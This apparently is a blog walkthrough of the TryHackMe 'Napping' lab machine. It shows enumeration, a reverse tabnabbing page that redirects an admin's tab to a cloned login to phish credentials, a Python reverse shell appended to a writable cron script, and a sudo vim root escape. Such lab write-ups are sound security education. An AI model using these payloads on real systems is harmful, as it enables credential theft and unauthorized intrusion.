---
title: "TryHackMe Napping Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-08-08 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,Napping,Walkthrough,Linux]
image :
    path : /assets/img/napping/banner.png
---

- Napping is a Linux Easy level machine on TryHackMe and it is all about a reverse tabnabbing attack . we submit a link that an admin reviews , abuse `window.opener` to redirect their tab to a cloned login page and steal the admin credentials , then pivot through a writable cron script and finish with a sudo vim escalation .

| Name       | Napping   |
| ---------- | --------- |
| Level      | Easy      |
| Technology | Linux     |
| Platform   | Tryhackme |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- the nmap scan shows just SSH and a web login on port 80 .

```bash
nmap -sC -sV -p- 10.201.103.167 --min-rate=5000 -oN result.txt
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))  Login
```

- the site has a login and a register page , so i made an account and logged in . once inside , `welcome.php` lets me submit a URL , and the key detail is that an admin reviews every link that gets submitted .

```bash
feroxbuster --url http://10.201.103.167/
```

![](/assets/img/napping/20250907203822.png)

- submitting a link just generates a clickable entry that the admin will later open . that is the whole attack surface , we need the admin to visit a page we control .

![](/assets/img/napping/20250907204017.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- the link on the page opens with `target="_blank"` and without `rel="noopener"` , which makes it vulnerable to reverse tabnabbing . when the admin clicks my link , my malicious page gets a handle to their original tab through `window.opener` , and i can quietly redirect that original tab to a fake login page .

- so i hosted a page that redirects the opener to my cloned admin login .

```html
<!DOCTYPE html>
<html>
<body>
<script>
window.opener.location = "http://10.13.30.5:8000/redir.html";
</script>
</body>
</html>
```

- and `redir.html` was a pixel copy of the real `/admin/login.php` , except the form posts the credentials to me .

![](/assets/img/napping/20250907215542.png)

- i submitted the malicious link , waited for the admin to review it , and their credentials dropped into my handler .

```
username=daniel&password=C@ughtm3napping123
```

- those worked over SSH , giving me a shell as daniel .

```bash
ssh daniel@10.201.103.167
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- daniel is a member of the `administrators` group . running linpeas and looking around , i found `/home/adrian/query.py` , a script owned by adrian but writable by the administrators group , and `site_status.txt` was being updated every minute , which means the script runs on a schedule as adrian .

```
-rw-rw-r-- 1 adrian administrators 480 Mar 16 2022 query.py
```

- so i just appended a python reverse shell to `query.py` and waited for the scheduled run to fire it back to my listener as adrian .

```python
import socket,os,subprocess
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("10.11.69.158",1234))
os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2)
subprocess.run(["/bin/bash","-i"])
```

![](/assets/img/napping/20250907221432.png)

- now as adrian i grabbed the user flag and checked sudo rights .

```bash
adrian@ip-10-201-103-167:~$ cat /home/adrian/user.txt
```

```
User adrian may run the following commands on ip-10-201-103-167:
    (root) NOPASSWD: /usr/bin/vim
```

- adrian can run vim as root without a password , and vim is a textbook GTFOBins shell escape . one command and we are root .

```bash
sudo /usr/bin/vim -c ':!/bin/sh'
```

![](/assets/img/napping/20250907222135.png)

- that wraps up Napping , a really nice box for actually understanding reverse tabnabbing in practice , followed by a group writable cron script and a sudo vim finish .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
